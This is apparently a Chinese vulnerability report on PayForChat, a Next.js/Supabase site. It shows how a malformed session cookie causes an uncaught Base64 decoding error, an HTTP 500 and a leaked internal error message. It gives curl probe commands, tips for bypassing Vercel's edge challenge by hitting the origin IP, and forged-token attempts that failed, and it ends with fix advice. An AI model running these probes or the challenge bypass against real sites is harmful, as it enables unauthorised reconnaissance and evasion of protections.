# PayForChat 畸形会话 Cookie → 未捕获 Base64 解码异常 500 并回显内部解码器错误

## 一句话
URL 编码语义下的「畸形会话 Cookie」是零成本探针：服务端 middleware 用 `base64url` 直接解码 `sb-<projectref>-auth-token` 的值，未做异常兜底，非法字符直接抛出未捕获异常 → HTTP 500，且错误原文被逐字回吐到响应体。

## 前置条件
- 零账号 / 零 Cookie / 零 Token（只需要一条畸形 Cookie）。
- 目标为 Next.js + Supabase GoTrue，且服务端（middleware / SSR）参与会话解析；会话 Cookie 名形如 `sb-<projectref>-auth-token`，值以 `base64-` 前缀包裹（@supabase/ssr 形态）。
- 通道：`curl --noproxy '*'` 直连（走平台/企业代理常见被改写或 TLS 000 假阴性）。主域被 Vercel Security Checkpoint 拦成 403 + `x-vercel-mitigated: challenge` 时，用 `--resolve <host>:443:<源站IP>` 直连源站，或换同一 deployment 的 `<project>.vercel.app` 默认域。
- 桌面 Chrome UA；串行单发即可（本形态不需要高频）。

## 复现步骤

### 0) 基线（必须先做，证明链路与站点正常）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
H=https://www.<target>
curl -sS --noproxy '*' -A "$UA" "$H/api/plans" -o /dev/null -w 'plans=%{http_code}/%{size_download}\n'
# 期望 200（或至少不是 403 挑战页 / 000）
```
> 如主域返回 403 + `x-vercel-mitigated: challenge`，改走 `--resolve` 或 `<project>.vercel.app`，见「常见失败原因」。

### 1) 主判据：未认证畸形 Cookie 打真实业务路由
```bash
curl -sS --noproxy '*' -A "$UA" \
  -H 'Cookie: sb-<REF>-auth-token=base64-@@@not-base64@@@' \
  -D - "$H/api/users/withdrawals" -w '\n[%{http_code} %{size_download}]\n'
```
命中判据（两点同时）：
- `HTTP/2 500`
- body 逐字含 `Invalid Base64-URL character "@" at position 0`，形如
  `{"success":false,"message":"Invalid Base64-URL character \"@\" at position 0"}`（78B）
- 换同族真实路由 `/api/users/accounts` 同样成立，只是信封键不同：
  `{"success":false,"error":"Invalid Base64-URL character \"@\" at position 0"}`（76B）

### 2) 中间件形态（`/api/admin/*` 前缀）
```bash
curl -sS --noproxy '*' -A "$UA" \
  -H 'Cookie: sb-<REF>-auth-token=base64-@@@not-base64@@@' \
  -D - "$H/api/admin/articles" -w '\n[%{http_code} %{size_download}]\n'
```
命中判据：
- `HTTP/2 500` / 98B / `{"success":false,"error":"Internal Server Error"}`
- 响应头 `x-vercel-error: MIDDLEWARE_INVOCATION_FAILED`，并带 `x-vercel-id: <region>::...`
- 3/3 轮稳定（同一请求重复三次全部一致）

### 3) 阴性对照（切割「全站统一拦截」的误判）
同一畸形 Cookie，分别打三个不存在路径：
```bash
for p in /api/zzz-nonexistent-74181 /api/adminx/articles /api/users/zzz-nonexistent-74181; do
  curl -sS --noproxy '*' -A "$UA" \
    -H 'Cookie: sb-<REF>-auth-token=base64-@@@not-base64@@@' \
    -D - "$H$p" -o /dev/null -w "$p => %{http_code}/%{size_download}\n"
done
```
期望全部 `404 / 30458B` 且带 `x-matched-path: /404`（Next.js 404 HTML）。
⇒ 500 只出现在「真实存在且解析会话」的路由上，不是边缘/WAF 的全站行为。

## 判据汇总
| 观测 | 含义 |
|---|---|
| 500 + `Invalid Base64-URL character "@" at position 0` | 未捕获的解码异常且错误原文外泄（主判据） |
| `/api/admin/*` 500 + `x-vercel-error: MIDDLEWARE_INVOCATION_FAILED` | 中间件在会话解析处崩溃，无兜底 |
| 随机路径 404 + `x-matched-path: /404` | 阴性对照成立，排除全站拦截 |
| 无 Cookie → 401「请先登录」；普通用户 Cookie → 403「需要管理员权限」 | 鉴权层本身正常，本项不是鉴权绕过 |

## 影响边界（不要超卖）
- 仅信息泄露：泄露「服务端使用 Base64-URL 解码 / 错误未包装」这一实现细节与技术栈指纹。
- 未取得会话、未读到任何业务字段、未绕过任何鉴权。12+ 种其它 Cookie 形态（空值、仅 `base64-`、裸 JWT、JSON 字符串、`{}`、类型错、8KB 超长、`%0a%0d%00`、双重 base64、截断真 Cookie、JSON 数组、数字、null、非法 UTF-8、重复同名、分块 `.0-.1`）与 GET/POST/OPTIONS/HEAD 全测：无一例 200、无任何业务字段。
- 伪造 `alg=none` / HS256 假签名 + `role=service_role` + `email=admin@...` 的信封打业务与后台路由一律 401。

## 常见失败原因（排错顺序）
1. **走代理**：平台 mitm/企业代理会改写 500 或直接 TLS 000；必须 `curl --noproxy '*'`，python 用 `requests trust_env=False` / `urllib ProxyHandler({})`。
2. **被边缘质询**：主域 403 + `x-vercel-mitigated: challenge` 时，`--resolve <host>:443:<源站IP>` 直连源站，或换同 deployment 的 `<project>.vercel.app`。
3. **Cookie 被 shell 吃掉**：整条 `-H 'Cookie: ...'` 用单引号包住，`@` 原样保留；不要在 `$` 变量里二次展开。
4. **Cookie 名不对**：必须是对应 deployment 的 `sb-<projectref>-auth-token`（project ref 从前端 bundle / `*.supabase.co` 主机名取），名字不对等于没带 → 只会得到 401。
5. **打的是不存在的路径**：会得到 404 而非 500，必须选真实路由（业务路由如 `/api/users/withdrawals`、`/api/users/accounts`，或 `/api/admin/*`）。
6. **目标没有服务端会话解析**：纯客户端 Supabase（仅浏览器读 session）不会触发该分支；该形态要求 Next.js middleware / SSR 侧解析 Cookie。
7. **不是同一 500 语义**：只有 body 出现 `Invalid Base64-URL character` 或头出现 `MIDDLEWARE_INVOCATION_FAILED` 才算；普通 500/502/超时不算。

## 修复建议
在读取会话 Cookie 处 `try/catch` 解码异常，视为「无会话」处理（401 / 跳登录），并且永不把底层异常字符串回吐给客户端；`/api/admin/*` 的 middleware 异常需统一收敛为固定错误体。